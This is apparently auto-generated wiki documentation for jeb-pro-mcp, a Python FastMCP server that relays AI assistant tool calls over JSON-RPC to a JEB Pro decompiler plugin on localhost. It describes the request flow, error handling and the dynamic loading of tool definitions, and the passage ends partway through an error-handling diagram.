| Client Side (MCP) | Server Side (JSON-RPC) |
|-------------------|------------------------|
| stdio transport | HTTP transport |
| MCP protocol | JSON-RPC 2.0 protocol |
| Modern Python 3.11+ | Jython 2.7 (JEB plugin) |
| AI assistants (RooCode, Cline, Cursor) | JEB Pro application |

The server is stateless and can be started/stopped independently of the JEB plugin. Each tool invocation results in a fresh HTTP connection to `localhost:16161/mcp`.

Sources: [README.md:1-132](), [jeb-mcp/src/jeb_mcp/server.py:1-92]()

---

## Core Components

### FastMCP Instance

The server creates a single `FastMCP` instance that manages the MCP protocol implementation:

```python
mcp = FastMCP("github.com/flankerhqd/jeb-pro-mcp", log_level="ERROR")
```

**Configuration parameters:**
- **Name**: `"github.com/flankerhqd/jeb-pro-mcp"` - Server identifier visible to clients
- **log_level**: `"ERROR"` - Required for Cline compatibility (see [jeb-mcp/src/jeb_mcp/server.py:9-10]())

The `FastMCP` instance automatically handles:
- stdio transport setup
- MCP protocol message parsing
- Tool discovery and registration
- Request routing to decorated functions

Sources: [jeb-mcp/src/jeb_mcp/server.py:7-10]()

### Tool Registration

All API methods are registered as MCP tools using the `@mcp.tool()` decorator. The server implements two types of tools:

1. **Native tool**: `check_connection()` - Defined directly in [jeb-mcp/src/jeb_mcp/server.py:57-68]()
2. **Generated tools**: 16 tools dynamically loaded from `server_generated.py`

The native `check_connection()` tool provides user-friendly diagnostic messages:

```python
@mcp.tool()
def check_connection() -> str:
    """Check if the JEB plugin is running"""
    try:
        metadata = make_jsonrpc_request("ping")
        return "Successfully connected to JEB Pro"
    except Exception:
        # Returns platform-specific keyboard shortcut hint
        return f"Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP ({shortcut}) to start the server?"
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Dynamic Code Loading

The server dynamically loads tool definitions from `server_generated.py` at startup using Python's `exec()` function:

```python
SCRIPT_DIR = os.path.dirname(os.path.realpath(__file__))
GENERATED_PY = os.path.join(SCRIPT_DIR, "server_generated.py")

def generate():
    with open(GENERATED_PY, "r", encoding="utf8") as f:
        code = f.read()
        exec(compile(code, GENERATED_PY, "exec"))

generate()  # Called at module level
```

This approach allows the generated tools to access:
- The `mcp` instance for `@mcp.tool()` decoration
- The `make_jsonrpc_request()` function for JSON-RPC calls
- Type annotations from [jeb-mcp/src/jeb_mcp/server_generated.py:3-5]()

**Why exec()**: The generated file contains tool definitions that need access to module-level variables (`mcp`, `make_jsonrpc_request`). Using `exec()` in the module's global namespace makes this possible without explicit imports.

Sources: [jeb-mcp/src/jeb_mcp/server.py:71-82]()

### JSON-RPC Client Bridge

The `make_jsonrpc_request()` function translates MCP tool calls into JSON-RPC 2.0 requests:

```python
def make_jsonrpc_request(method: str, *params):
    """Make a JSON-RPC request to the JEB plugin"""
    global jsonrpc_request_id
    conn = http.client.HTTPConnection("localhost", 16161)
    request = {
        "jsonrpc": "2.0",
        "method": method,
        "params": list(params),
        "id": jsonrpc_request_id,
    }
```

**Key characteristics:**
- Creates a fresh HTTP connection for each request (no connection pooling)
- Increments `jsonrpc_request_id` for request tracking
- POST requests to `/mcp` endpoint
- Returns `"success"` for `None` results (LLM compatibility - see [jeb-mcp/src/jeb_mcp/server.py:47-49]())
- Formats errors with code, message, and optional data fields

For detailed documentation of error handling and response formatting, see [JSON-RPC Client](#3.2).

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

## Architecture Diagram

```mermaid
graph TB
    subgraph "Client Process"
        CLIENT["AI Assistant<br/>(RooCode/Cline/Cursor)"]
    end
    
    subgraph "server.py Process"
        FASTMCP["FastMCP Instance<br/>log_level='ERROR'"]
        CHECK["check_connection()<br/>@mcp.tool"]
        GENERATED["server_generated.py<br/>16 @mcp.tool functions"]
        JSONRPC["make_jsonrpc_request()<br/>HTTP client"]
        
        FASTMCP -->|"manages"| CHECK
        FASTMCP -->|"manages"| GENERATED
        CHECK -->|"calls"| JSONRPC
        GENERATED -->|"calls"| JSONRPC
    end
    
    subgraph "JEB Pro Process"
        PLUGIN["MCP.py Plugin<br/>JSON-RPC Server<br/>127.0.0.1:16161"]
    end
    
    CLIENT <-->|"stdio<br/>MCP protocol"| FASTMCP
    JSONRPC -->|"HTTP POST /mcp<br/>JSON-RPC 2.0"| PLUGIN
    PLUGIN -->|"JSON response"| JSONRPC
    
    EXEC["exec(server_generated.py)<br/>at module load"]
    EXEC -.->|"defines"| GENERATED
```

**Component descriptions:**

| Component | Type | Purpose |
|-----------|------|---------|
| `FastMCP` | Library instance | Manages MCP protocol, tool registration, stdio transport |
| `check_connection()` | Native tool | Verifies JEB plugin availability with helpful error messages |
| `server_generated.py` | Generated code | Defines 16 API tools with type annotations and documentation |
| `make_jsonrpc_request()` | Bridge function | Translates tool calls to JSON-RPC requests |
| `exec()` | Dynamic loader | Loads generated tools into module namespace at startup |

Sources: [jeb-mcp/src/jeb_mcp/server.py:1-92](), [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

---

## Request Flow

**Typical request flow for a tool invocation:**

```mermaid
sequenceDiagram
    participant Client as "AI Assistant"
    participant FastMCP as "FastMCP Instance"
    participant Tool as "Tool Function<br/>(server_generated.py)"
    participant JSONRPC as "make_jsonrpc_request()"
    participant HTTP as "HTTPConnection<br/>localhost:16161"
    participant Plugin as "MCP.py Plugin"
    
    Client->>FastMCP: "MCP request via stdin<br/>get_method_decompiled_code(...)"
    activate FastMCP
    
    FastMCP->>FastMCP: "Parse MCP message"
    FastMCP->>Tool: "Route to @mcp.tool function"
    activate Tool
    
    Tool->>JSONRPC: "make_jsonrpc_request('get_method_decompiled_code', filepath, sig)"
    activate JSONRPC
    
    JSONRPC->>JSONRPC: "Increment request ID"
    JSONRPC->>HTTP: "Create HTTPConnection"
    activate HTTP
    
    JSONRPC->>HTTP: "POST /mcp<br/>{jsonrpc: '2.0', method: ..., params: ..., id: N}"
    HTTP->>Plugin: "HTTP request"
    activate Plugin
    
    Plugin->>Plugin: "Process request"
    Plugin-->>HTTP: "JSON response<br/>{result: '...decompiled code...'}"
    deactivate Plugin
    
    HTTP-->>JSONRPC: "HTTP response"
    deactivate HTTP
    
    JSONRPC->>JSONRPC: "Parse JSON<br/>Check for errors"
    JSONRPC-->>Tool: "Return result string"
    deactivate JSONRPC
    
    Tool-->>FastMCP: "Return result"
    deactivate Tool
    
    FastMCP->>FastMCP: "Format MCP response"
    FastMCP-->>Client: "MCP response via stdout"
    deactivate FastMCP
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/server_generated.py:71-93]()

---

## Server Entry Point

The server provides a standard Python entry point:

```python
def main():
    argparse.ArgumentParser(description="JEB Pro MCP Server")
    mcp.run(transport="stdio")

if __name__ == "__main__":
    main()
```

**Execution characteristics:**
- **Transport**: `"stdio"` - Reads MCP requests from stdin, writes responses to stdout
- **Blocking**: `mcp.run()` blocks indefinitely until stdin is closed
- **No CLI arguments**: The `ArgumentParser` is created but not used (likely for future extensions)
- **Process model**: One server process per client connection

**Launch mechanism** (configured in client configs):
```bash
uv --directory jeb-mcp/src/jeb_mcp run server.py
```

The `uv` package manager:
1. Resolves dependencies from `pyproject.toml`
2. Creates/activates virtual environment
3. Executes `server.py` in the correct directory context

Sources: [jeb-mcp/src/jeb_mcp/server.py:85-91](), [README.md:56-106]()

---

## Key Features

### LLM-Friendly Response Handling

The server converts `None` results to `"success"` strings to improve LLM comprehension:

```python
result = data["result"]
# NOTE: LLMs do not respond well to empty responses
if result is None:
    result = "success"
return result
```

This ensures that write operations (like `rename_class_name`) return meaningful text instead of null values.

Sources: [jeb-mcp/src/jeb_mcp/server.py:46-50]()

### Enhanced Error Messages

Error responses from the JEB plugin are reformatted for clarity:

```python
if "error" in data:
    error = data["error"]
    code = error["code"]
    message = error["message"]
    pretty = f"JSON-RPC error {code}: {message}"
    if "data" in error:
        pretty += "\n" + error["data"]
    raise Exception(pretty)
```

This provides a single, formatted exception message that includes the error code, message, and optional stack trace or additional context.

Sources: [jeb-mcp/src/jeb_mcp/server.py:37-44]()

### Platform-Specific Help Messages

The `check_connection()` tool detects the operating system to provide accurate keyboard shortcuts:

```python
if sys.platform == "darwin":
    shortcut = "Ctrl+Option+M"
else:
    shortcut = "Ctrl+Alt+M"
return f"Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP ({shortcut}) to start the server?"
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:64-68]()

---

## Tool Categories

The server exposes 17 tools across 7 categories:

| Category | Tool Count | Example Methods |
|----------|-----------|----------------|
| Connectivity | 2 | `ping`, `check_connection` |
| Manifest | 1 | `get_manifest` |
| Activities | 3 | `get_all_exported_activities`, `get_exported_activities_count` |
| Decompilation | 2 | `get_class_decompiled_code`, `get_method_decompiled_code` |
| Analysis | 4 | `get_method_callers`, `get_method_overrides`, `get_superclass` |
| Introspection | 2 | `get_class_methods`, `get_class_fields` |
| Refactoring | 3 | `rename_class_name`, `rename_method_name`, `rename_class_field` |

For complete API documentation, see [API Reference](#4).

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

---

## Stateless Design

The FastMCP server maintains **no persistent state**:

- No cached APK data (caching is handled by the JEB plugin)
- No connection pooling (new HTTP connection per request)
- No session management
- Request ID counter is the only mutable state

This design allows:
- Multiple server instances to connect to the same JEB plugin
- Server restarts without affecting JEB plugin state
- Simple error recovery (just restart the server)

The JEB plugin (see [APK Artifact Management](#2.3)) handles all stateful operations including the 10-APK cache.

Sources: [jeb-mcp/src/jeb_mcp/server.py:12-54]()

---

## Generated Tool Example

Each tool in `server_generated.py` follows a consistent pattern:

```python
@mcp.tool()
def get_method_decompiled_code(
    filepath: Annotated[str, "full apk file path."],
    method_signature: Annotated[str, "the method_signature needs to be..."],
) -> str:
    """Get the decompiled code of the given method in the APK file..."""
    return make_jsonrpc_request(
        "get_method_decompiled_code", filepath, method_signature
    )
```

**Pattern components:**
1. `@mcp.tool()` decorator for registration
2. Type-annotated parameters with documentation strings
3. Docstring describing functionality
4. Single-line implementation calling `make_jsonrpc_request()`
5. Method name matches between MCP tool and JSON-RPC call

This pattern enables automatic tool discovery by the FastMCP library and provides rich metadata for AI assistants.

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:71-93]()

---

## Related Components

For more information about the FastMCP server ecosystem:

- **Server Architecture Details**: See [Server Architecture](#3.1)
- **JSON-RPC Implementation**: See [JSON-RPC Client](#3.2)
- **Execution and Troubleshooting**: See [Running the Server](#3.3)
- **JEB Plugin Backend**: See [JEB Pro Plugin (MCP.py)](#2)
- **Client Configuration**: See [Client Configuration](#5)
- **API Methods**: See [API Reference](#4)

---

# Page: Server Architecture

# Server Architecture

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



## Purpose and Scope

This document describes the architecture of the FastMCP server component (`server.py`), which serves as a protocol translation layer between external MCP clients (RooCode, Cline, Cursor) and the JEB Pro plugin's JSON-RPC server. This page focuses on the server's internal structure, initialization sequence, and protocol translation mechanism.

For information about the JSON-RPC client implementation details, see [JSON-RPC Client](#3.2). For instructions on running the server, see [Running the Server](#3.3). For the overall system architecture, see [Architecture Overview](#1.2).

---

## System Position and Role

The FastMCP server occupies a critical position in the jebmcp architecture as a **stateless protocol bridge**. It accepts MCP protocol commands via stdio and translates them into JSON-RPC 2.0 calls to the JEB plugin.

```mermaid
graph TB
    subgraph External["External MCP Clients"]
        RooCode["RooCode"]
        Cline["Cline"]
        Cursor["Cursor"]
    end
    
    subgraph ServerPy["server.py Process"]
        FastMCPInstance["FastMCP Instance<br/>(mcp object)"]
        CheckConn["check_connection<br/>@mcp.tool"]
        Generated["server_generated.py<br/>(16 tools)"]
        JSONRPCClient["make_jsonrpc_request<br/>function"]
        
        FastMCPInstance --> CheckConn
        FastMCPInstance --> Generated
        Generated --> JSONRPCClient
        CheckConn --> JSONRPCClient
    end
    
    subgraph JEBPlugin["JEB Pro Plugin"]
        JSONRPCServer["JSON-RPC Server<br/>localhost:16161/mcp"]
    end
    
    RooCode -->|"stdio<br/>(MCP protocol)"| FastMCPInstance
    Cline -->|"stdio<br/>(MCP protocol)"| FastMCPInstance
    Cursor -->|"stdio<br/>(MCP protocol)"| FastMCPInstance
    
    JSONRPCClient -->|"HTTP POST<br/>(JSON-RPC 2.0)"| JSONRPCServer
```

**Server Architecture: Protocol Bridge Position**

The server is **transport-agnostic** on the client side (uses stdio) and **HTTP-based** on the backend side, enabling compatibility with any MCP client while maintaining a simple HTTP interface to JEB Pro.

Sources: [jeb-mcp/src/jeb_mcp/server.py:1-92]()

---

## FastMCP Instance Initialization

The server creates a single global `FastMCP` instance that manages the MCP protocol lifecycle and tool registration.

### Instance Configuration

| Property | Value | Purpose |
|----------|-------|---------|
| Name | `"github.com/flankerhqd/jeb-pro-mcp"` | Identifies the server in MCP protocol exchanges |
| Log Level | `"ERROR"` | Reduces verbosity for Cline compatibility |
| Transport | `"stdio"` | Enables communication via standard input/output |

The log level configuration is critical for client compatibility:

```python
# The log_level is necessary for Cline to work: https://github.com/jlowin/fastmcp/issues/81
mcp = FastMCP("github.com/flankerhqd/jeb-pro-mcp", log_level="ERROR")
```

Setting `log_level="ERROR"` prevents FastMCP's internal logging from interfering with the stdio-based MCP protocol, which requires clean stdin/stdout streams. Without this configuration, debug logs would corrupt the JSON-RPC communication channel.

Sources: [jeb-mcp/src/jeb_mcp/server.py:9-10]()

---

## Protocol Translation Layer

The `make_jsonrpc_request` function is the **core translation mechanism** that converts MCP tool calls into JSON-RPC 2.0 requests.

```mermaid
graph LR
    MCPTool["MCP Tool Call<br/>(from @mcp.tool)"]
    MakeRequest["make_jsonrpc_request<br/>(method, *params)"]
    HTTPConn["HTTPConnection<br/>localhost:16161"]
    JSONRequest["JSON-RPC 2.0 Request<br/>{jsonrpc, method, params, id}"]
    HTTPPost["HTTP POST /mcp"]
    Response["HTTP Response"]
    ParseJSON["json.loads()"]
    ErrorCheck["Error Check<br/>(if 'error' in data)"]
    ResultTransform["Result Transform<br/>(None → 'success')"]
    ReturnValue["Return Value"]
    
    MCPTool --> MakeRequest
    MakeRequest --> HTTPConn
    MakeRequest --> JSONRequest
    JSONRequest --> HTTPPost
    HTTPPost --> HTTPConn
    HTTPConn --> Response
    Response --> ParseJSON
    ParseJSON --> ErrorCheck
    ErrorCheck -->|"No error"| ResultTransform
    ErrorCheck -->|"Has error"| Exception["Raise Exception<br/>(pretty formatted)"]
    ResultTransform --> ReturnValue
```

**JSON-RPC Request Flow**

### Request Structure

The function constructs a standard JSON-RPC 2.0 request object:

```python
request = {
    "jsonrpc": "2.0",
    "method": method,
    "params": list(params),
    "id": jsonrpc_request_id,
}
```

- **jsonrpc**: Protocol version identifier (always "2.0")
- **method**: The JEB plugin method name (e.g., `"get_method_decompiled_code"`)
- **params**: Positional arguments as a list
- **id**: Auto-incrementing request identifier for correlation

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-26]()

### Connection Management

Each request creates a **fresh HTTP connection** to `localhost:16161`:

```python
conn = http.client.HTTPConnection("localhost", 16161)
```

The connection is always closed in a `finally` block, ensuring no connection leaks even when errors occur. This stateless design allows the server to be restarted without affecting the JEB plugin's state.

Sources: [jeb-mcp/src/jeb_mcp/server.py:18](), [jeb-mcp/src/jeb_mcp/server.py:53-54]()

### Error Handling and Formatting

The function provides **LLM-friendly error messages** by transforming JSON-RPC error responses:

```python
if "error" in data:
    error = data["error"]
    code = error["code"]
    message = error["message"]
    pretty = f"JSON-RPC error {code}: {message}"
    if "data" in error:
        pretty += "\n" + error["data"]
    raise Exception(pretty)
```

This formatting ensures error messages are:
1. **Human-readable**: Combines code and message in natural language
2. **Detailed**: Includes optional error data (e.g., stack traces)
3. **Single string**: Easy for LLMs to process and display to users

Sources: [jeb-mcp/src/jeb_mcp/server.py:37-44]()

### LLM Compatibility Transform

The function includes a critical transformation for LLM clients:

```python
result = data["result"]
# NOTE: LLMs do not respond well to empty responses
if result is None:
    result = "success"
return result
```

This converts `null` responses (typical for operations that don't return data) into the string `"success"`, preventing LLMs from misinterpreting empty responses as errors. This is particularly important for write operations like `rename_class_name`.

Sources: [jeb-mcp/src/jeb_mcp/server.py:46-50]()

---

## Connection Health Check Tool

The `check_connection` tool is the **only tool defined directly in server.py**. All other tools are dynamically loaded from `server_generated.py`.

```mermaid
stateDiagram-v2
    [*] --> CheckConnection: "User calls check_connection"
    
    CheckConnection --> MakePing: "make_jsonrpc_request('ping')"
    
    MakePing --> Success: "Connection successful"
    MakePing --> Failure: "Exception raised"
    
    Success --> ReturnSuccess: "Return 'Successfully connected to JEB Pro'"
    
    Failure --> DetectPlatform: "Determine OS"
    DetectPlatform --> MacOS: "sys.platform == 'darwin'"
    DetectPlatform --> OtherOS: "Not macOS"
    
    MacOS --> ReturnError: "Return error with Ctrl+Option+M"
    OtherOS --> ReturnError: "Return error with Ctrl+Alt+M"
    
    ReturnSuccess --> [*]
    ReturnError --> [*]
```

**Connection Health Check State Machine**

### Platform-Specific Guidance

The tool provides **platform-aware instructions** for starting the JEB plugin:

| Platform | Keyboard Shortcut | Detection Method |
|----------|------------------|------------------|
| macOS | `Ctrl+Option+M` | `sys.platform == "darwin"` |
| Windows/Linux | `Ctrl+Alt+M` | Default case |

This guidance helps users understand how to start the JSON-RPC server inside JEB Pro if the connection fails.

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-69]()

### Tool Registration

The `@mcp.tool()` decorator registers the function as an MCP tool:

```python
@mcp.tool()
def check_connection() -> str:
    """Check if the JEB plugin is running"""
```

The decorator:
1. Exposes the function to MCP clients
2. Uses the docstring as the tool's description
3. Infers parameter and return types from the function signature

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-59]()

---

## Dynamic Tool Loading Mechanism

The server uses **runtime code execution** to dynamically load tool definitions from `server_generated.py`. This design enables tool definitions to be updated without modifying `server.py`.

```mermaid
graph TD
    ServerInit["server.py initialization"]
    DefineVars["Define file paths<br/>SCRIPT_DIR<br/>GENERATED_PY"]
    GenerateFunc["generate() function"]
    OpenFile["Open server_generated.py"]
    ReadCode["Read file contents"]
    CompileCode["compile(code, GENERATED_PY, 'exec')"]
    ExecCode["exec(compiled_code)"]
    RegisterTools["Tools registered with<br/>@mcp.tool decorators"]
    
    ServerInit --> DefineVars
    DefineVars --> GenerateFunc
    GenerateFunc --> OpenFile
    OpenFile --> ReadCode
    ReadCode --> CompileCode
    CompileCode --> ExecCode
    ExecCode --> RegisterTools
    
    RegisterTools --> Main["main() function callable"]
```

**Dynamic Tool Loading Sequence**

### File Path Resolution

The server locates files relative to its own location:

```python
SCRIPT_DIR = os.path.dirname(os.path.realpath(__file__))
JEB_PLUGIN_PY = os.path.join(SCRIPT_DIR, "MCP.py")
GENERATED_PY = os.path.join(SCRIPT_DIR, "server_generated.py")
```

This ensures the server can find `server_generated.py` regardless of the working directory, which is critical when launched by client tools like RooCode or Cline.

Sources: [jeb-mcp/src/jeb_mcp/server.py:71-73]()

### Code Generation Process

The `generate()` function executes `server_generated.py` in the current namespace:

```python
def generate():
    with open(GENERATED_PY, "r", encoding="utf8") as f:
        code = f.read()
        exec(compile(code, GENERATED_PY, "exec"))
```

Key aspects:
1. **UTF-8 encoding**: Ensures compatibility with non-ASCII characters in comments
2. **compile() before exec()**: Enables proper error reporting with filename
3. **exec() in global scope**: Allows tool decorators to register with the `mcp` instance

The `generate()` function is called at **module load time** (line 82), ensuring all tools are registered before the server starts.

Sources: [jeb-mcp/src/jeb_mcp/server.py:76-82]()

### Why Dynamic Loading?

This architecture provides several benefits:

| Benefit | Explanation |
|---------|-------------|
| **Separation of Concerns** | Auto-generated code doesn't pollute the main server logic |
| **Maintainability** | Tool definitions can be regenerated without touching `server.py` |
| **Extensibility** | New tools can be added by regenerating `server_generated.py` |
| **Single Source of Truth** | Tool definitions can be generated from JEB plugin's RPC registry |

For details on the code generation process, see [Code Generation](#6.4).

Sources: [jeb-mcp/src/jeb_mcp/server.py:76-82]()

---

## Main Entry Point and Execution

The server's entry point configures and starts the FastMCP server with stdio transport.

```mermaid
sequenceDiagram
    participant User
    participant Shell
    participant MainFunc as "main()"
    participant ArgParse as "argparse.ArgumentParser"
    participant MCPRun as "mcp.run()"
    participant Stdio as "stdio transport"
    participant Client as "MCP Client"
    
    User->>Shell: "uv run server.py"
    Shell->>MainFunc: "__main__ execution"
    MainFunc->>ArgParse: "Create parser (unused)"
    MainFunc->>MCPRun: "mcp.run(transport='stdio')"
    MCPRun->>Stdio: "Start stdio listener"
    Stdio->>Client: "Ready for requests"
    
    loop Request/Response Cycle
        Client->>Stdio: "MCP request (stdin)"
        Stdio->>MCPRun: "Parse and route"
        MCPRun->>Stdio: "MCP response"
        Stdio->>Client: "Response (stdout)"
    end
```

**Server Execution Flow**

### Entry Point Function

```python
def main():
    argparse.ArgumentParser(description="JEB Pro MCP Server")
    mcp.run(transport="stdio")
```

The `main()` function:
1. **Creates an ArgumentParser**: Currently unused, but reserved for future CLI options
2. **Starts the MCP server**: Blocks indefinitely, processing requests via stdio

The stdio transport enables integration with any tool that can launch a subprocess and communicate via standard streams.

Sources: [jeb-mcp/src/jeb_mcp/server.py:85-91]()

### Module Guard

The standard Python module guard ensures `main()` is only called when executed as a script:

```python
if __name__ == "__main__":
    main()
```

This allows `server.py` to be imported as a module (e.g., for testing) without automatically starting the server.

Sources: [jeb-mcp/src/jeb_mcp/server.py:90-91]()

---

## Component Interaction Summary

The following table summarizes the key components and their responsibilities:

| Component | Type | Responsibility | Statefulness |
|-----------|------|---------------|--------------|
| `mcp` | `FastMCP` instance | MCP protocol handling, tool routing | Stateless |
| `make_jsonrpc_request` | Function | Protocol translation, HTTP communication | Stateless |
| `check_connection` | MCP tool | Connection health check, user guidance | Stateless |
| `generate()` | Function | Dynamic tool loading from `server_generated.py` | Executed once at startup |
| `main()` | Function | Entry point, server initialization | N/A |
| `jsonrpc_request_id` | Global integer | Request correlation identifier | Mutable state |

The only **mutable state** in the entire server is `jsonrpc_request_id`, which auto-increments for each request. This minimal statefulness makes the server highly reliable and easy to reason about.

---

## Key Architectural Decisions

### 1. Stateless Design
The server maintains no state about JEB projects, loaded APKs, or previous requests. All state is managed by the JEB plugin, making the server **restartable without loss of context**.

### 2. Fresh Connections Per Request
Each JSON-RPC call creates a new HTTP connection rather than using connection pooling. This simplifies error handling and prevents connection state bugs, with negligible performance impact for human-driven workflows.

### 3. Global FastMCP Instance
The `mcp` instance is created at module scope rather than inside `main()`. This enables the `generate()` function to register tools at import time, ensuring all tools are available before the server starts.

### 4. Dynamic Code Execution
Using `exec()` to load `server_generated.py` allows the tool definitions to be regenerated independently of the main server logic. This is critical for maintainability in a code-generation workflow.

### 5. LLM-First Error Handling
Error messages and null result transforms are designed specifically for LLM consumption, recognizing that the primary users are AI assistants rather than human developers.

Sources: [jeb-mcp/src/jeb_mcp/server.py:1-92]()

---

# Page: JSON-RPC Client

# JSON-RPC Client

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



## Purpose and Scope

This page documents the JSON-RPC client implementation in the FastMCP server that communicates with the JEB plugin's JSON-RPC server. The client is responsible for HTTP connection management, request/response serialization, error handling, and LLM-friendly response formatting.

For information about the server side of this protocol, see [JSON-RPC Server](#2.2). For the overall FastMCP server architecture, see [Server Architecture](#3.1).

---

## Client Function Overview

The JSON-RPC client is implemented as a single function `make_jsonrpc_request` that handles all communication with the JEB plugin. This function is called by every MCP tool to execute operations in JEB Pro.

### make_jsonrpc_request Function

The core client function is located at [jeb-mcp/src/jeb_mcp/server.py:15-54](). It accepts a method name and variable parameters, then executes a JSON-RPC 2.0 call over HTTP.

**Function Signature:**
```python
def make_jsonrpc_request(method: str, *params)
```

**Parameters:**
- `method`: The JSON-RPC method name to invoke (e.g., "get_manifest", "ping")
- `*params`: Variable positional arguments passed as the JSON-RPC params array

**Returns:** The result field from the JSON-RPC response, or "success" if the result is None

**Raises:** Exception with formatted error message if the JSON-RPC response contains an error

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

## Request/Response Flow

The following diagram illustrates the complete lifecycle of a JSON-RPC client request:

**Diagram: JSON-RPC Client Request/Response Lifecycle**

```mermaid
sequenceDiagram
    participant Tool as "MCP Tool Function<br/>(server_generated.py)"
    participant Client as "make_jsonrpc_request<br/>(server.py:15-54)"
    participant HTTPConn as "HTTPConnection<br/>(localhost:16161)"
    participant JEB as "JSON-RPC Server<br/>(MCP.py)"
    
    Tool->>Client: make_jsonrpc_request("get_manifest", "/path/to.apk")
    activate Client
    
    Client->>Client: Increment jsonrpc_request_id<br/>(global counter)
    
    Client->>Client: Build request dict:<br/>{jsonrpc, method, params, id}
    
    Client->>HTTPConn: HTTPConnection("localhost", 16161)
    activate HTTPConn
    
    Client->>HTTPConn: POST /mcp<br/>Content-Type: application/json<br/>Body: JSON request
    
    HTTPConn->>JEB: HTTP POST
    activate JEB
    
    JEB->>JEB: Process request<br/>Execute method
    
    alt Success Case
        JEB-->>HTTPConn: 200 OK<br/>{jsonrpc, result, id}
        HTTPConn-->>Client: Response data
        Client->>Client: Parse JSON response
        Client->>Client: Extract result field
        
        alt Result is None
            Client->>Client: Replace None with "success"<br/>(LLM compatibility)
        end
        
        Client-->>Tool: Return result
    else Error Case
        JEB-->>HTTPConn: 200 OK<br/>{jsonrpc, error, id}
        HTTPConn-->>Client: Response with error
        Client->>Client: Parse error:<br/>code, message, data
        Client->>Client: Format pretty error:<br/>"JSON-RPC error {code}: {message}\n{data}"
        Client-->>Tool: raise Exception(pretty_error)
    end
    
    deactivate JEB
    
    Client->>HTTPConn: conn.close()
    deactivate HTTPConn
    deactivate Client
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

## Connection Management

### HTTP Client Configuration

The client uses Python's built-in `http.client.HTTPConnection` for communication. Connection parameters are hardcoded for localhost communication.

| Parameter | Value | Location |
|-----------|-------|----------|
| Host | `localhost` | [server.py:18]() |
| Port | `16161` | [server.py:18]() |
| Endpoint | `/mcp` | [server.py:30]() |
| Method | `POST` | [server.py:28]() |
| Content-Type | `application/json` | [server.py:32]() |

Sources: [jeb-mcp/src/jeb_mcp/server.py:18-32]()

### Connection Lifecycle

Each request creates a new HTTP connection that is closed after the response is received. The connection lifecycle is managed with a try-finally block to ensure proper cleanup:

1. **Create connection** [server.py:18](): `HTTPConnection("localhost", 16161)`
2. **Make request** [server.py:28-33](): POST with JSON payload
3. **Read response** [server.py:34-35](): Get response and decode JSON
4. **Always close** [server.py:54](): `conn.close()` in finally block

This stateless approach means no connection pooling or keep-alive is implemented. Each JSON-RPC call opens and closes its own connection.

Sources: [jeb-mcp/src/jeb_mcp/server.py:18-54]()

---

## JSON-RPC 2.0 Protocol Implementation

### Request Format

The client constructs JSON-RPC 2.0 compliant requests with the following structure:

```json
{
  "jsonrpc": "2.0",
  "method": "get_manifest",
  "params": ["/path/to/app.apk"],
  "id": 1
}
```

**Field Descriptions:**

| Field | Type | Description | Code Location |
|-------|------|-------------|---------------|
| `jsonrpc` | string | Protocol version, always "2.0" | [server.py:20]() |
| `method` | string | The RPC method to invoke | [server.py:21]() |
| `params` | array | Positional parameters as a list | [server.py:22]() |
| `id` | integer | Unique request identifier | [server.py:23]() |

Sources: [jeb-mcp/src/jeb_mcp/server.py:19-24]()

### Request ID Management

The client maintains a global counter `jsonrpc_request_id` that increments for each request:

- **Initial value**: `1` [server.py:12]()
- **Incremented**: Before each request [server.py:25]()
- **Purpose**: Allows matching responses to requests in asynchronous scenarios (though this client is synchronous)

Sources: [jeb-mcp/src/jeb_mcp/server.py:12-25]()

### Response Format

The client expects JSON-RPC 2.0 compliant responses in one of two forms:

**Success Response:**
```json
{
  "jsonrpc": "2.0",
  "result": <any value>,
  "id": 1
}
```

**Error Response:**
```json
{
  "jsonrpc": "2.0",
  "error": {
    "code": -32600,
    "message": "Invalid Request",
    "data": "Additional error details"
  },
  "id": 1
}
```

The client checks for the presence of the `error` field to determine success or failure [server.py:37]().

Sources: [jeb-mcp/src/jeb_mcp/server.py:34-50]()

---

## Error Handling

### Error Detection and Formatting

The client implements sophisticated error handling to provide clear, actionable error messages:

**Diagram: Error Handling Flow**

```mermaid
flowchart TD
    Start["make_jsonrpc_request called"]
    
    Start --> CreateConn["Create HTTPConnection<br/>(localhost:16161)"]
    
    CreateConn --> TryBlock["Try Block"]
    
    TryBlock --> SendReq["Send POST request"]
    SendReq --> ReadResp["Read response"]
    ReadResp --> ParseJSON["Parse JSON response"]
    ParseJSON --> CheckError{"Check for<br/>'error' field?"}
    
    CheckError -->|No error| ExtractResult["Extract result field"]
    ExtractResult --> CheckNone{"result == None?"}
    
    CheckNone -->|Yes| ReplaceSuccess["Replace with 'success'<br/>(LLM compatibility)"]
    CheckNone -->|No| ReturnResult["Return result"]
    ReplaceSuccess --> ReturnResult
    
    CheckError -->|Has error| ParseError["Parse error object:<br/>code, message, data"]
    ParseError --> FormatPretty["Format pretty error:<br/>'JSON-RPC error {code}: {message}'"]
    FormatPretty --> CheckData{"Has 'data'<br/>field?"}
    CheckData -->|Yes| AppendData["Append '\n' + data"]
    CheckData -->|No| RaiseException["raise Exception(pretty)"]
    AppendData --> RaiseException
    
    TryBlock --> CatchException["Exception raised"]
    CatchException --> FinallyBlock["Finally Block"]
    RaiseException --> FinallyBlock
    ReturnResult --> FinallyBlock
    
    FinallyBlock --> CloseConn["conn.close()"]
    CloseConn --> End["Return or raise"]
    
    style CheckError fill:#fff4e1
    style CheckNone fill:#e1ffe1
